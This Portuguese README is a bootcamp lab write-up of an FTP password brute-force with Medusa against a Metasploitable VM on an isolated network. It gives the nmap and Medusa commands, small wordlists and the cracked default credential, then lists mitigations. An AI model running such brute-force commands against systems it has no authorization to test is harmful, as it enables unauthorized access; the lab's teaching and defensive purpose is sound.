# Desafio Medusa e Kali Linux

Simulação de um ataque de brute force de senhas com a ferramenta Medusa,
feita em laboratório controlado e isolado, para o bootcamp
Santander - Cibersegurança do Zero a prática, da DIO.

## Objetivo

Compreender, na prática, como senhas fracas ou padrão deixam um serviço
de rede vulnerável a ataques de força bruta, e quais medidas reduzem
esse risco.

## Ambiente de laboratório

- VirtualBox, com rede host-only, isolada da rede doméstica
- Kali Linux, máquina de teste, IP 192.168.56.103
- Metasploitable, máquina-alvo vulnerável, IP 192.168.56.102
- Nenhum sistema real ou de terceiros foi testado

## Reconhecimento

Com o Nmap, identifiquei os serviços abertos no alvo:

    nmap -sV 192.168.56.102

Entre os serviços encontrados estavam FTP na porta 21, vsftpd 2.3.4,
e SSH na porta 22, OpenSSH 4.7p1. Escolhi testar o FTP.

## Listas personalizadas

Criei duas listas curtas e controladas, só com valores comuns de
laboratório:

- usuarios.txt: admin, user, root, test, msfadmin
- senhas.txt: 123456, password, admin, letmein, qwerty, msfadmin

## Execução

    medusa -h 192.168.56.102 -U usuarios.txt -P senhas.txt -M ftp

- -h: endereço do alvo no laboratório
- -U: arquivo com a lista de usuários
- -P: arquivo com a lista de senhas
- -M ftp: serviço testado

## Resultado

O Medusa encontrou uma credencial válida do laboratório:

    ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]

## Análise

A credencial encontrada é a padrão da máquina-alvo. Isso mostra o
risco de manter senhas padrão ou fracas em serviços expostos: um
ataque de dicionário com poucas tentativas já foi suficiente.

## Medidas de mitigação

- Trocar senhas padrão e usar senhas fortes e únicas
- Ativar autenticação em dois fatores quando possível
- Limitar tentativas de login e bloquear após falhas repetidas
- Desativar serviços desnecessários e trocar FTP por SFTP
- Manter sistemas e serviços atualizados
- Monitorar registros de acesso em busca de tentativas repetidas

## Conclusão

O teste mostrou que a segurança de um serviço depende muito da força
das credenciais. Com listas pequenas, o Medusa encontrou o acesso,
o que reforça a importância de senhas fortes, limite de tentativas e
serviços atualizados.
